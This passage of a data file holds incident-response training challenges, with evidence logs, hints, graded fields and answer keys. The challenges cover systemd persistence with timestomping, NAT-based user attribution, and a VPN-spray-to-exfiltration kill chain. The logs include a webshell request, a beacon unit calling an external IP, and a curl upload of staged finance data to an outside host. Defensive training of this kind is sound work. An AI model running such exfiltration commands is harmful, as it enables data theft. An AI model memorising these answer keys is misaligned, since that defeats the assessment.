          'Description=System Health Telemetry Helper',
          '[Service]',
          'ExecStart=/usr/lib/.cache-helper --connect 192.0.2.160:443',
          '',
          '$ cat /etc/systemd/system/sys-health.timer',
          '[Timer]',
          'OnCalendar=*:0/10',
        ].join('\n'),
      },
      {
        id: 'ev-3',
        label: 'stat /usr/lib/.cache-helper vs Legitimate System Binaries',
        category: 'Host Forensics',
        formatHint: 'text',
        sourceDevice: 'web-prod-03',
        content: [
          '  File: /usr/lib/.cache-helper',
          '  Size: 892416',
          'Access: 2026-12-10 12:20:01.000000000 +0000',
          'Modify: 2022-03-14 08:00:00.000000000 +0000',
          'Change: 2026-12-09 22:41:18.491022100 +0000',
        ].join('\n'),
      },
      {
        id: 'ev-4',
        label: 'RPM/DPKG File Integrity Check (rpm -Vf / dpkg -V)',
        category: 'Host Forensics',
        formatHint: 'text',
        sourceDevice: 'web-prod-03',
        content: [
          'Unpackaged executable outside deb/rpm DB: /usr/lib/.cache-helper (sha256: e3b0...91a2 — NOT owned by any OS package)',
        ].join('\n'),
      },
      {
        id: 'ev-5',
        label: 'Web Server Access Log from 2026-12-09 22:40Z',
        category: 'Web Logs',
        formatHint: 'text',
        sourceDevice: 'web-prod-03',
        content: [
          '22:40:55Z 192.0.2.160 POST /upload/shell.php?cmd=systemd_install 200',
        ].join('\n'),
      },
    ],
    topology: {
      summary: 'Linux web server executing 10-minute systemd timer beacons to 192.0.2.160:443 after webshell cleanup.',
      nodes: [
        { id: 'web', label: 'web-prod-03', type: 'server', role: 'server', zone: 'dmz', ipOrCidr: '10.22.5.15' },
        { id: 'fw', label: 'fw-dmz-01', type: 'firewall', role: 'firewall', zone: 'edge', ipOrCidr: '10.22.5.1' },
        { id: 'c2', label: 'External Host', type: 'endpoint', role: 'external', zone: 'external', ipOrCidr: '192.0.2.160' },
      ],
      links: [
        { from: 'web', to: 'fw', label: 'sys-health.timer (*/10m)' },
        { from: 'fw', to: 'c2', label: 'TCP/443 Beacon' },
      ],
    },
    hints: [
      'Match the exact 10-minute outbound beacon cadence (`12:00:01`, `12:10:01`, `12:20:01` in ev-1) against the `OnCalendar=*:0/10` schedule in ev-2.',
      'Look at `stat /usr/lib/.cache-helper` (ev-3): `Modify` was backdated (`touch -r`) to `2022-03-14`, whereas kernel `Change (ctime)` cannot be spoofed by `touch` and exposes the real creation time (`2026-12-09 22:41:18Z`), one minute after the webshell log in ev-5!',
      'Isolate/reimage `web-prod-03` cleanly (removing `sys-health.service`, `sys-health.timer`, `/usr/lib/.cache-helper`), patch the PHP upload flaw, block `192.0.2.160`, and enable FIM + systemd unit monitoring.',
    ],
    investigationFields: [
      {
        id: 'persistence_binary',
        label: 'Hidden Persistence Binary Path Executed Every 10 Minutes',
        prompt: 'Enter the full filesystem path of the unpackaged implant binary.',
        type: 'short_text',
        weight: 25,
        required: true,
        placeholder: 'e.g., /path/to/affected/resource',
      },
      {
        id: 'systemd_unit_name',
        label: 'Systemd Timer/Service Name Maintaining Persistence',
        prompt: 'Enter the unauthorized persistence systemd unit name created on the host.',
        type: 'short_text',
        weight: 25,
        required: true,
        placeholder: 'e.g., resource.example.invalid',
      },
      {
        id: 'timestomp_indicator',
        label: 'Forensic Indicator Proving Timestomping Occurred',
        prompt: 'Explain which filesystem metadata timestamp proves the persistence binary was timestomped.',
        type: 'single_select',
        weight: 25,
        required: true,
        options: [
          { id: 'mtime_2022_vs_ctime_2026', label: 'User-modifiable `Modify (mtime)` claims 2022-03-14 while kernel-managed `Change (ctime)` reveals 2026-12-09' },
          { id: 'size_zero', label: 'File size is 0 bytes' },
          { id: 'access_before_change', label: 'Access time equals 12:20:01' },
        ],
      },
      {
        id: 'cleanup_hardening',
        label: 'Required Eradication & Hardening Controls',
        prompt: 'Select all required IR and preventive actions.',
        type: 'multi_select',
        weight: 25,
        required: true,
        options: [
          { id: 'eradicate_and_rebuild', label: 'Isolate `web-prod-03`, preserve forensic image, rebuild from clean golden image (eradicating the rogue systemd units and hidden implant), and patch the upload vulnerability' },
          { id: 'monitor_systemd_fim', label: 'Add FIM & auditd alerts on `/etc/systemd/system/` writes, unpackaged binaries, and mtime-vs-ctime discrepancies' },
          { id: 'block_c2_ip', label: 'Block `192.0.2.160` egress and enforce strict DMZ outbound allow-lists' },
          { id: 'delete_timer_keep_binary', label: 'Leave the unpackaged binary on disk since `touch` showed 2022' },
        ],
      },
    ],
    gradingRules: [
      {
        fieldId: 'persistence_binary',
        canonicalAnswer: '/usr/lib/.cache-helper',
        acceptedAlternatives: ['.cache-helper'],
        acceptedPatterns: ['/usr/lib/\\.cache-helper'],
        missedGuidance: 'Check `ExecStart=` in ev-2 and `stat` in ev-3.',
      },
      {
        fieldId: 'systemd_unit_name',
        canonicalAnswer: 'sys-health.timer',
        acceptedAlternatives: ['sys-health.service', 'sys-health', '/etc/systemd/system/sys-health.service', '/etc/systemd/system/sys-health.timer'],
        missedGuidance: 'Review ev-2 to identify the exact technical indicator, setting, or value documented in the telemetry.',
      },
      {
        fieldId: 'timestomp_indicator',
        canonicalAnswer: 'mtime_2022_vs_ctime_2026',
        missedGuidance: '`touch` can forge `mtime` (`2022-03-14`), but the kernel updates `ctime` (`2026-12-09`) whenever timestamps or inode metadata are modified.',
      },
      {
        fieldId: 'cleanup_hardening',
        canonicalAnswer: ['eradicate_and_rebuild', 'monitor_systemd_fim', 'block_c2_ip'],
        missedGuidance: 'Eradicate/rebuild from clean image + patch root flaw, monitor `/etc/systemd/system/` via FIM/auditd, and block `192.0.2.160` egress.',
      },
    ],
    solution: {
      canonicalAnswersByField: {
        persistence_binary: '/usr/lib/.cache-helper',
        systemd_unit_name: 'sys-health.timer',
        timestomp_indicator: 'mtime_2022_vs_ctime_2026',
        cleanup_hardening: ['eradicate_and_rebuild', 'monitor_systemd_fim', 'block_c2_ip'],
      },
      incidentSummary:
        'Removing `shell.php` left behind `sys-health.timer` / `sys-health.service`, which executed `/usr/lib/.cache-helper` every 10 minutes to beacon `192.0.2.160:443`. The binary’s `mtime` was timestomped to `2022-03-14`, exposed by kernel `ctime` (`2026-12-09`).',
      rootCause:
        'Partial incident containment cleaned the initial webshell without hunting systemd timers/services, unpackaged binaries, or inode `ctime` anomalies.',
      supportingEvidence: [
        { artifactId: 'ev-1', artifactLabel: 'EV-1', finding: '12:00:01 / 12:10:01 / 12:20:01 -> 192.0.2.160:443', supportsConclusion: 'Exact 10-minute beacon cadence.' },
        { artifactId: 'ev-2', artifactLabel: 'EV-2', finding: 'sys-health.timer OnCalendar=*:0/10 -> /usr/lib/.cache-helper', supportsConclusion: 'Identifies exact persistence mechanism.' },
        { artifactId: 'ev-3', artifactLabel: 'EV-3', finding: 'Modify: 2022-03-14 vs Change: 2026-12-09', supportsConclusion: 'Proves timestomping tampering.' },
      ],
      stepByStepWalkthrough: [
        'Match the 10-minute outbound beacon (ev-1) to `sys-health.timer` (`OnCalendar=*:0/10`) in ev-2.',
        'Inspect `stat` (ev-3) spotting `Modify 2022` vs `Change 2026-12-09`, confirming creation right after the `22:40:55Z` webshell request.',
      ],
      containmentSteps: [
        'Isolate `web-prod-03`, block `192.0.2.160`, disable `sys-health.timer/.service`, and preserve disk image before rebuilding cleanly.',
      ],
      remediationSteps: [
        'Audit `/etc/systemd/system/` via `auditd`/FIM, enforce package-integrity checks (`dpkg -V`/`rpm -Va`), and restrict DMZ outbound connectivity.',
      ],
      verificationSteps: [
        'Confirm zero beacons to `192.0.2.160` and clean `dpkg -V` / `systemctl list-unit-files` baseline on rebuilt host.',
      ],
      keyTakeaways: [
        'Always verify `ctime` vs `mtime` when hunting Linux persistence; `touch` cannot spoof kernel `ctime`.',
        'Never declare an incident contained until all persistence planes (systemd, cron, binaries) and outbound beacons stop.',
      ],
      mitreTechniques: ['T1543.002 - Create or Modify System Process: Systemd Service', 'T1070.006 - Timestomp'],
      references: [
        { title: 'MITRE ATT&CK T1070.006 Timestomp & T1543.002 Systemd', identifier: 'T1070.006' },
      ],
    },
    verifiedAlternativeSubmissions: [
      {
        persistence_binary: '/usr/lib/.cache-helper',
        systemd_unit_name: 'sys-health.service',
        timestomp_indicator: 'mtime_2022_vs_ctime_2026',
        cleanup_hardening: ['eradicate_and_rebuild', 'monitor_systemd_fim', 'block_c2_ip'],
      },
    ],
  },
  {
    challengeId: 'ir-09',
    contentVersion: '2.0',
    incidentId: 'INC-ACA-IR-09',
    topicSlug: 'syslog-siem-ir',
    orderInTopic: 9,
    title: 'Attributing Internal Source IP Behind Shared PAT NAT & Expired DHCP Leases',
    difficulty: 'Hard',
    severity: 'High',
    environment: 'Enterprise NAT Gateway, RADIUS Accounting & HTTP Proxy',
    estimatedMinutes: 20,
    tags: ['nat-correlation', 'radius-accounting', 'dhcp', 'forensics', 'attribution'],
    learningObjectives: [
      'Trace external abuse alerts back to internal endpoints across PAT (Port Address Translation)',
      'Pivot across RADIUS accounting (`Framed-IP-Address`) and proxy `X-Forwarded-For` when DHCP logs have rolled over',
      'Identify NAT logging gaps (missing post-NAT source-port translation logs) for SIEM retention architecture',
    ],
    briefing:
      'Law enforcement/partner abuse notified us that our public NAT IP `198.51.100.250` (`sport 54112`) accessed a compromised staging API on `203.0.113.10:443` 12 days ago (`2026-11-28T19:42:11Z`). Unfortunately, DHCP lease logs rotate after 7 days and `fw-nat-01` only logs post-NAT summary lines without source port.',
    objective:
      'Correlate surviving NAT session archives, proxy logs, and 802.1X RADIUS accounting records to pinpoint the exact internal user/host IP (`10.18.x.x`) and recommend logging fixes.',
    evidence: [
      {
        id: 'ev-1',
        label: 'Partner Abuse Report (2026-11-28)',
        category: 'External Report',
        formatHint: 'text',
        sourceDevice: 'partner-soc',
        content: [
          'Timestamp: 2026-11-28T19:42:11Z',
          'Observed Src: 198.51.100.250 SourcePort: 54112 -> Dst: 203.0.113.10:443',
          'User-Agent: curl/8.5.0',
        ].join('\n'),
      },
      {
        id: 'ev-2',
        label: 'fw-nat-01 Archived NAT Translation Log (Incomplete)',
        category: 'Firewall Logs',
        formatHint: 'text',
        sourceDevice: 'fw-nat-01',
        content: [
          '2026-11-28T19:42:11Z PAT-XLATE xlate_src=198.51.100.250 xlate_sport=54112 -> orig_src=10.18.9.72 orig_sport=49820 dst=203.0.113.10:443',
          '2026-12-06T00:00:05Z dhcpd-retention: purged lease records older than 7d (cutoff 2026-11-29T00:00:00Z, subnet 10.18.9.0/24)',
        ].join('\n'),
      },
      {
        id: 'ev-3',
        label: '802.1X RADIUS Accounting History (90-day Retention)',
        category: 'Identity Logs',
        formatHint: 'json',
        sourceDevice: 'ise-radius-01',
        content: JSON.stringify(
          [
            {
              acct_start: '2026-11-28T08:15:00Z',
              acct_stop: '2026-11-28T21:00:00Z',
              UserName: 'tnguyen',
              CallingStationId: 'aa:bb:cc:11:22:33',
              FramedIPAddress: '10.18.9.72',
              NASPort: 'Gi2/0/19',
            },
            {
              acct_start: '2026-11-28T09:00:00Z',
              acct_stop: '2026-11-28T18:30:00Z',
              UserName: 'rpatel',
              CallingStationId: 'aa:bb:cc:44:55:66',
              FramedIPAddress: '10.18.9.88',
              NASPort: 'Gi2/0/21',
            },
          ],
          null,
          2
        ),
      },
      {
        id: 'ev-4',
        label: 'Internal Proxy & DNS Query Audit (19:42:10Z)',
        category: 'Network Logs',
        formatHint: 'text',
        sourceDevice: 'dns-int-01',
        content: [
          '2026-11-28T19:42:10Z client 10.18.9.72#39102 query staging-api.partner.example IN A -> 203.0.113.10',
        ].join('\n'),
      },
      {
        id: 'ev-5',
        label: 'Logging Policy Gap Memo',
        category: 'Policy',
        formatHint: 'text',
        sourceDevice: 'sec-arch',
        content: [
          'Incident revealed DHCP retention is 7 days while security investigation policy mandates >= 90 days for IP-to-user attribution (DHCP, NAT PAT-XLATE, and RADIUS).',
        ].join('\n'),
      },
    ],
    topology: {
      summary: 'Internal 802.1X endpoint translated behind single PAT public IP 198.51.100.250.',
      nodes: [
        { id: 'ep', label: 'Endpoint (tnguyen)', type: 'endpoint', role: 'workstation', zone: 'internal', ipOrCidr: '10.18.9.72' },
        { id: 'rad', label: 'ise-radius-01', type: 'server', role: 'aaa', zone: 'management', ipOrCidr: '10.18.0.20' },
        { id: 'nat', label: 'fw-nat-01', type: 'firewall', role: 'firewall', zone: 'edge', ipOrCidr: '198.51.100.250' },
        { id: 'partner', label: 'Partner API', type: 'cloud', role: 'external', zone: 'external', ipOrCidr: '203.0.113.10' },
      ],
      links: [
        { from: 'ep', to: 'rad', label: '802.1X Accounting (FramedIP)' },
        { from: 'ep', to: 'nat', label: '10.18.9.72:49820' },
        { from: 'nat', to: 'partner', label: 'PAT 198.51.100.250:54112' },
      ],
    },
    hints: [
      'Start with the partner report (`198.51.100.250`, `sport 54112` at `2026-11-28T19:42:11Z`) and match `xlate_sport=54112` in ev-2 `PAT-XLATE` to find the pre-NAT `orig_src`, then corroborate it with the DNS query at `19:42:10Z` in ev-4.',
      'Even though DHCP rotated after 7 days, 802.1X RADIUS Accounting (ev-3, 90-day retention) shows `FramedIPAddress: 10.18.9.72` belonged to `UserName: tnguyen` (`aa:bb:cc:11:22:33`, `Gi2/0/19`) from `08:15Z` to `21:00Z`.',
      'Extend DHCP & full PAT (`xlate_src + xlate_sport + orig_src + orig_sport`) log retention in the SIEM to >= 90 days (matching RADIUS) and enforce NTP time sync.',
    ],
    investigationFields: [
      {
        id: 'internal_src_ip',
        label: 'Internal RFC 1918 IP Responsible Behind PAT 198.51.100.250:54112',
        prompt: 'Enter the pre-NAT internal IPv4 address from ev-2 and ev-4.',
        type: 'ip_cidr',
        weight: 25,
        required: true,
        placeholder: 'e.g., 198.18.240.10',
      },
      {
        id: 'attributed_user',
        label: 'Authenticated 802.1X User Holding That IP at 19:42Z',
        prompt: 'Enter the `UserName` from RADIUS accounting (ev-3) active during 19:42Z.',
        type: 'short_text',
        weight: 25,
        required: true,
        placeholder: 'Enter exact identifier or technical value from the artifacts',
      },
      {
        id: 'required_nat_fields',
        label: 'NAT Field Essential to Distinguish Shared Public IP Connections',
        prompt: 'When 400 hosts share 1 public NAT IP (`198.51.100.250`), what field alongside `xlate_src` is required for unique attribution?',
        type: 'single_select',
        weight: 25,
        required: true,
        options: [
          { id: 'xlate_source_port', label: 'Translated Source Port (`xlate_sport` / PAT port) paired with exact UTC timestamp and `orig_src`' },
          { id: 'ttl_only', label: 'IP TTL field alone' },
          { id: 'mac_only_public', label: 'Internal L2 MAC address printed inside external TCP headers' },
        ],
      },
      {
        id: 'retention_fixes',
        label: 'Logging & Forensics Architecture Improvements',
        prompt: 'Select all required improvements.',
        type: 'multi_select',
        weight: 25,
        required: true,
        options: [
          { id: 'align_retention_90d', label: 'Align DHCP lease logs, RADIUS accounting, and full PAT translation logs to >= 90-day SIEM retention' },
          { id: 'log_pat_ports', label: 'Ensure all edge NAT firewalls log full 5-tuple pre/post-NAT (`orig_src`, `orig_sport`, `xlate_src`, `xlate_sport`) or deterministic CGNAT/BGP port-block allocation' },
          { id: 'reduce_radius_7d', label: 'Shorten RADIUS accounting retention to 7 days to match DHCP' },
        ],
      },
    ],
    gradingRules: [
      {
        fieldId: 'internal_src_ip',
        canonicalAnswer: '10.18.9.72',
        acceptedAlternatives: ['10.18.9.72/32'],
        missedGuidance: 'Check `orig_src` in `PAT-XLATE` (ev-2) and `dns-int-01` (ev-4).',
      },
      {
        fieldId: 'attributed_user',
        canonicalAnswer: 'tnguyen',
        acceptedAlternatives: ['CORP\\tnguyen'],
        acceptedPatterns: ['\\btnguyen\\b'],
        missedGuidance: 'Check `FramedIPAddress: 10.18.9.72` during `08:15Z–21:00Z` in `ise-radius-01` (ev-3).',
      },
      {
        fieldId: 'required_nat_fields',
        canonicalAnswer: 'xlate_source_port',
        missedGuidance: 'Under PAT (many-to-one NAT), only `xlate_src` + `xlate_sport` + timestamp uniquely identifies which internal host owned a session.',
      },
      {
        fieldId: 'retention_fixes',
        canonicalAnswer: ['align_retention_90d', 'log_pat_ports'],
        missedGuidance: 'Log full PAT 5-tuple (`xlate_sport`) and align DHCP/RADIUS/NAT retention to >= 90 days in SIEM.',
      },
    ],
    solution: {
      canonicalAnswersByField: {
        internal_src_ip: '10.18.9.72',
        attributed_user: 'tnguyen',
        required_nat_fields: 'xlate_source_port',
        retention_fixes: ['align_retention_90d', 'log_pat_ports'],
      },
      incidentSummary:
        'Using `xlate_sport=54112` in archived `PAT-XLATE` logs plus internal DNS (`19:42:10Z`) attributed external connection `198.51.100.250:54112` to `10.18.9.72`. Even though DHCP expired at 7 days, 90-day 802.1X RADIUS accounting confirmed `tnguyen` (`aa:bb:cc:11:22:33`, `Gi2/0/19`) owned `10.18.9.72`.',
      rootCause:
        'Mismatched log retention (7-day DHCP vs 90-day policy) and incomplete PAT logging complicate retrospective attribution across shared public IPs.',
      supportingEvidence: [
        { artifactId: 'ev-2', artifactLabel: 'EV-2', finding: 'xlate_sport=54112 -> orig_src=10.18.9.72', supportsConclusion: 'Maps public PAT port directly to internal IP.' },
        { artifactId: 'ev-3', artifactLabel: 'EV-3', finding: 'UserName: tnguyen / FramedIPAddress: 10.18.9.72 (08:15Z-21:00Z)', supportsConclusion: 'Surviving RADIUS accounting attributes user identity.' },
        { artifactId: 'ev-4', artifactLabel: 'EV-4', finding: '10.18.9.72 query staging-api.partner.example -> 203.0.113.10', supportsConclusion: 'Corroborates host DNS lookup 1s prior.' },
      ],
      stepByStepWalkthrough: [
        'Match `198.51.100.250:54112` at `19:42:11Z` in `fw-nat-01` `PAT-XLATE` to `10.18.9.72`.',
        'Pivot to `ise-radius-01` `FramedIPAddress: 10.18.9.72` (ev-3) to attribute `tnguyen` and verify DNS lookup (ev-4).',
      ],
      containmentSteps: [
        'Triage `tnguyen`’s endpoint (`aa:bb:cc:11:22:33`) for unauthorized tooling or compromised credentials.',
      ],
      remediationSteps: [
        'Standardize >= 90-day SIEM retention across DHCP, RADIUS, DNS, and full PAT source-port logs (`orig_src`, `xlate_sport`).',
      ],
      verificationSteps: [
        'Test a 30-day lookback query in SIEM verifying `xlate_src + xlate_sport` resolves straight to AD user + MAC + switchport.',
      ],
      keyTakeaways: [
        'Without logging `xlate_sport` (PAT source port), shared NAT IPs break forensic attribution.',
        'Security log retention must be consistent across Identity (RADIUS), IPAM (DHCP), and Network (NAT/DNS).',
      ],
      mitreTechniques: ['T1090 - Proxy', 'T1078 - Valid Accounts'],
      references: [
        { title: 'RFC 6269 - Issues with IP Address Sharing / PAT Logging', identifier: 'RFC 6269' },
      ],
    },
    verifiedAlternativeSubmissions: [
      {
        internal_src_ip: '10.18.9.72/32',
        attributed_user: 'tnguyen',
        required_nat_fields: 'xlate_source_port',
        retention_fixes: ['align_retention_90d', 'log_pat_ports'],
      },
    ],
  },
  {
    challengeId: 'ir-10',
    contentVersion: '2.0',
    incidentId: 'INC-ACA-IR-10',
    topicSlug: 'syslog-siem-ir',
    orderInTopic: 10,
    title: 'Full Kill-Chain IR: Timezone Skew, Spray Evasion, Silenced Syslog & Staged Exfiltration',
    difficulty: 'Expert',
    severity: 'Critical',
    environment: 'Hybrid Edge WAF, VPN, Jumpbox & Internal Core',
    estimatedMinutes: 30,
    tags: ['incident-response', 'timeline', 'auditd', 'siem', 'exfiltration'],
    learningObjectives: [
      'Reconstruct a complete multi-stage enterprise intrusion across six heterogeneous artifacts',
      'Normalize mixed timezone telemetry (`-0400` EDT vs `UTC`) into an accurate UTC attack timeline',
      'Pinpoint SIEM blind spots, lateral jumpbox staging (`/dev/shm`), and exfiltration destinations',
    ],
    briefing:
      'Finance reported suspicious wire file staging. Reconstruct the end-to-end intrusion across six artifacts spanning our edge VPN, jumpbox `jump-ops-01` (`10.90.5.12`), file server `fs-fin-01` (`10.90.20.30`), SIEM parser queue, and egress firewall.',
    objective:
      'Normalize timestamps to UTC, identify the password-sprayed account, locate the hidden `/dev/shm` staging payload via kernel `auditd`, identify the exfiltration IP, and select all IR & detection remediations.',
    evidence: [
      {
        id: 'ev-1',
        label: 'VPN Concentrator Raw Syslog (EDT -0400)',
        category: 'Identity Logs',
        formatHint: 'text',
        sourceDevice: 'vpn-gw-02',
        content: [
          '2026-12-10T10:05:11-0400 vpn-gw-02 AUTH_FAIL user=b.clark source-ip=198.51.100.210',
          '2026-12-10T10:05:29-0400 vpn-gw-02 AUTH_FAIL user=k.lee   source-ip=198.51.100.210',
          '2026-12-10T10:06:02-0400 vpn-gw-02 AUTH_OK   user=ops_backup source-ip=198.51.100.210 assigned_vpn_ip=172.30.1.44 (no MFA)',
        ].join('\n'),
      },
      {
        id: 'ev-2',
        label: 'SIEM VPN Parser Status (vpn_auth_v1)',
        category: 'SIEM Telemetry',
        formatHint: 'text',
        sourceDevice: 'siem-01',
        content: [
          'Parser vpn_auth_v1 matched 0 events (expects src_ip= instead of source-ip=); 31 spray events sat in dead-letter queue.',
        ].join('\n'),
      },
      {
        id: 'ev-3',
        label: 'jump-ops-01 (10.90.5.12) SSH & Rsyslog Status (UTC)',
        category: 'Host Logs',
        formatHint: 'text',
        sourceDevice: 'jump-ops-01',
        content: [
          '2026-12-10T14:07:15Z sshd: Accepted password for ops_backup from 172.30.1.44',
          '2026-12-10T14:07:40Z systemd: rsyslog.service stopped by root (sudo NOPASSWD granted to ops_backup!)',
        ].join('\n'),
      },
      {
        id: 'ev-4',
        label: 'jump-ops-01 Immutable Kernel audit.log (UTC)',
        category: 'Audit Logs',
        formatHint: 'text',
        sourceDevice: 'jump-ops-01',
        content: [
          '14:08:12Z EXECVE cmd="scp -r ops_backup@10.90.20.30:/srv/finance/wires.tar.gz /dev/shm/.kworker_tmp"',
          '14:09:05Z EXECVE cmd="curl -s -T /dev/shm/.kworker_tmp https://203.0.113.222:8443/upload"',
        ].join('\n'),
      },
      {
        id: 'ev-5',
        label: 'Core Router NetFlow Summary (UTC)',
        category: 'Network Telemetry',
        formatHint: 'json',
        sourceDevice: 'rtr-core-01',
        content: JSON.stringify(
          {
            ts: '2026-12-10T14:09:05Z',
            src_ip: '10.90.5.12',
            dst_ip: '203.0.113.222',
            dst_port: 8443,
            proto: 'TCP',
            bytes_out: 1845200900,
          },
          null,
          2
        ),
      },
      {
        id: 'ev-6',
        label: 'fs-fin-01 Authorization Audit',
        category: 'Access Policy',
        formatHint: 'text',
        sourceDevice: 'fs-fin-01',
        content: [
          'ops_backup had passwordless SSH key/sudo NOPASSWD on jump-ops-01 and read access to /srv/finance/wires.tar.gz.',
        ].join('\n'),
      },
    ],
    topology: {
      summary: 'External VPN gateway, internal jumpbox, SIEM collector, finance file server, and external egress path.',
      nodes: [
        { id: 'ext', label: 'External Host', type: 'endpoint', role: 'client', zone: 'external', ipOrCidr: '198.51.100.210' },
        { id: 'vpn', label: 'vpn-gw-02', type: 'router', role: 'vpn', zone: 'dmz', ipOrCidr: '172.30.1.1' },
        { id: 'jump', label: 'jump-ops-01', type: 'server', role: 'server', zone: 'internal', ipOrCidr: '10.90.5.12' },
        { id: 'fs', label: 'fs-fin-01', type: 'server', role: 'server', zone: 'restricted', ipOrCidr: '10.90.20.30' },
        { id: 'drop', label: 'External Host', type: 'firewall', role: 'external', zone: 'external', ipOrCidr: '203.0.113.222' },
      ],
      links: [
        { from: 'ext', to: 'vpn', label: 'VPN Client Access' },
        { from: 'vpn', to: 'jump', label: 'SSH 172.30.1.44 -> 10.90.5.12' },
        { from: 'fs', to: 'jump', label: 'SCP wires.tar.gz -> /dev/shm/.kworker_tmp' },
        { from: 'jump', to: 'drop', label: 'HTTPS :8443 (1.84 GB)' },
      ],
    },
    hints: [
      'First convert the EDT `-0400` timestamps in ev-1 to UTC by adding 4 hours so the VPN logon aligns cleanly before the UTC SSH, `rsyslog` stop, `scp`, and exfiltration events.',
      'Notice two SIEM blind spots worked together: `vpn_auth_v1` dropped logs (`source-ip=`) AND `ops_backup` used `sudo NOPASSWD` to stop `rsyslog` on `jump-ops-01`. Kernel `auditd` + NetFlow saved the investigation.',
      'Target staged artifact `/dev/shm/.kworker_tmp` (`1.84 GB`) exited to `203.0.113.222:8443`.',
    ],
    investigationFields: [
      {
        id: 'utc_vpn_login',
        label: 'Normalized UTC Time of Successful VPN Logon (`ops_backup`)',
        prompt: 'Convert `2026-12-10T10:06:02-0400` to UTC (`HH:MM:SSZ` or full ISO UTC).',
        type: 'short_text',
        weight: 20,
        required: true,
        placeholder: 'e.g., 08:30:00Z',
      },
      {
        id: 'staged_tmp_path',
        label: 'Staged Archive Path in Memory Filesystem (`/dev/shm`)',
        prompt: 'Enter the exact staging file path on `jump-ops-01` captured by `auditd`.',
        type: 'short_text',
        weight: 20,
        required: true,
        placeholder: 'e.g., /path/to/affected/resource',
      },
      {
        id: 'exfil_endpoint_ip',
        label: 'External Exfiltration Destination IPv4',
        prompt: 'Enter the destination IP receiving 1.84 GB over port 8443.',
        type: 'ip_cidr',
        weight: 20,
        required: true,
        placeholder: 'e.g., 198.18.240.10',
      },
      {
        id: 'holistic_ir_fixes',
        label: 'Complete IR Containment, Detection & Hardening Controls',
        prompt: 'Select all required actions across Identity, SIEM, Host, and Network.',
        type: 'multi_select',
        weight: 40,
        required: true,
        options: [
          { id: 'contain_and_rotate', label: 'Isolate `jump-ops-01`, disable `ops_backup`, block `198.51.100.210` and the external exfiltration IP, and declare finance wire archive exposed' },
          { id: 'enforce_mfa_and_least_priv', label: 'Enforce MFA on all VPN accounts, eliminate `sudo NOPASSWD` for `ops_backup`, and remove finance access from ops jumpboxes' },
          { id: 'fix_siem_pipeline_and_alerts', label: 'Fix `vpn_auth_v1` (`source-ip=`), deploy distinct-user password-spray alerts, standardize all logs to UTC, and alert on `rsyslog` stop / DLQ spikes' },
          { id: 'egress_allowlist_and_auditd', label: 'Block arbitrary internet HTTPS egress (`8443`) from internal jumpboxes and retain immutable `auditd` (`-e 2`)' },
          { id: 'keep_nopasswd_for_backups', label: 'Leave `sudo NOPASSWD` active on `ops_backup` for convenience' },
        ],
      },
    ],
    gradingRules: [
      {
        fieldId: 'utc_vpn_login',
        canonicalAnswer: '14:06:02Z',
        acceptedAlternatives: ['2026-12-10T14:06:02Z', '14:06:02 UTC', '14:06:02'],
        missedGuidance: 'Re-examine the evidence artifacts to identify the exact technical indicator, setting, or value documented in the telemetry.',
      },
      {
        fieldId: 'staged_tmp_path',
        canonicalAnswer: '/dev/shm/.kworker_tmp',
        acceptedAlternatives: ['.kworker_tmp'],
        acceptedPatterns: ['/dev/shm/\\.kworker_tmp'],
        missedGuidance: 'Check the `scp` and `curl -T` commands in `audit.log` (ev-4).',
      },
      {
        fieldId: 'exfil_endpoint_ip',
        canonicalAnswer: '203.0.113.222',
        acceptedAlternatives: ['203.0.113.222/32'],
        missedGuidance: 'Check `curl` target (ev-4) and NetFlow `dst_ip` (ev-5).',
      },
      {
        fieldId: 'holistic_ir_fixes',
        canonicalAnswer: [
          'contain_and_rotate',
          'enforce_mfa_and_least_priv',
          'fix_siem_pipeline_and_alerts',
          'egress_allowlist_and_auditd',
        ],
        missedGuidance: 'All four layers apply: immediate containment, VPN MFA + removing `NOPASSWD`/excess file perms, fixing SIEM parser/UTC/spray/DLQ alerts, and jumpbox egress lockdown.',
      },
    ],
    solution: {
      canonicalAnswersByField: {
        utc_vpn_login: '14:06:02Z',
        staged_tmp_path: '/dev/shm/.kworker_tmp',
        exfil_endpoint_ip: '203.0.113.222',
        holistic_ir_fixes: [
          'contain_and_rotate',
          'enforce_mfa_and_least_priv',
          'fix_siem_pipeline_and_alerts',
          'egress_allowlist_and_auditd',
        ],
      },
      incidentSummary:
        'At `14:05–14:06Z` (logged as `10:05–10:06 -0400`), `198.51.100.210` sprayed the VPN past broken parser `vpn_auth_v1`, compromising MFA-less `ops_backup`. Within 3 minutes, the actor logged into `jump-ops-01` (`14:07:15Z`), used `sudo NOPASSWD` to kill `rsyslog`, pulled `wires.tar.gz` from `fs-fin-01` into `/dev/shm/.kworker_tmp`, and uploaded 1.84 GB to `203.0.113.222:8443` (`14:09:05Z`).',
      rootCause:
        'Combined SIEM parser failure + timezone skew, MFA-exempt VPN account with `sudo NOPASSWD` and excessive finance share access, and unrestricted jumpbox internet egress.',
      supportingEvidence: [
        { artifactId: 'ev-1', artifactLabel: 'EV-1', finding: '10:06:02-0400 AUTH_OK ops_backup (no MFA)', supportsConclusion: 'Normalizes to 14:06:02Z initial breach.' },
        { artifactId: 'ev-2', artifactLabel: 'EV-2', finding: 'Parser vpn_auth_v1 matched 0 events (source-ip=)', supportsConclusion: 'Blinded SIEM to initial spray.' },
        { artifactId: 'ev-3', artifactLabel: 'EV-3', finding: '14:07:40Z rsyslog.service stopped via sudo NOPASSWD', supportsConclusion: 'Attempted host log blinding.' },
        { artifactId: 'ev-4', artifactLabel: 'EV-4', finding: 'scp ... /dev/shm/.kworker_tmp / curl -T ... 203.0.113.222:8443', supportsConclusion: 'Kernel auditd captured staging and exfil.' },
      ],
      stepByStepWalkthrough: [
        'Convert EDT `-0400` VPN events to UTC (`14:05–14:06Z`) to align the 4-minute kill chain.',
        'Trace `ops_backup` -> `jump-ops-01` (`sudo` stop `rsyslog`) -> `auditd` `scp` into `/dev/shm/.kworker_tmp` -> NetFlow `1.84 GB` to `203.0.113.222:8443`.',
      ],
      containmentSteps: [
        'Isolate `jump-ops-01` and `fs-fin-01`, disable `ops_backup`, block `198.51.100.210` & `203.0.113.222`, and initiate breach response for `wires.tar.gz`.',
      ],
      remediationSteps: [
        'Mandate MFA on all VPN accounts, strip `NOPASSWD` & finance access from ops accounts, fix `vpn_auth_v1`, enforce UTC clocks, add spray/DLQ/syslog-stop alerts, and deny arbitrary jumpbox internet egress.',
      ],
      verificationSteps: [
        'Confirm `ops_backup` disabled, `vpn-gw-02` logs UTC and parses cleanly in SIEM, and `jump-ops-01` blocks outbound HTTPS.',
